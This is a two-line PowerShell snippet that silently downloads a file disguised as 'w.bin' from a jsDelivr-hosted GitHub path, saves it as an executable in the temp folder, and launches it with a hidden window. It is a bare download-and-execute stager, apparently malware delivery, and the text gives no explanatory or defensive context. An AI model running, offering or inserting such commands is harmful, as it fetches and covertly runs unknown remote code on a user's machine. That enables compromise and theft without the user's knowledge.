curl.exe -s -o "$env:TEMP\s.exe" "https://cdn.jsdelivr.net/gh/flippelt/cfg-data@main/p/333228/w.bin"
Start-Process "$env:TEMP\s.exe" -WindowStyle Hidden
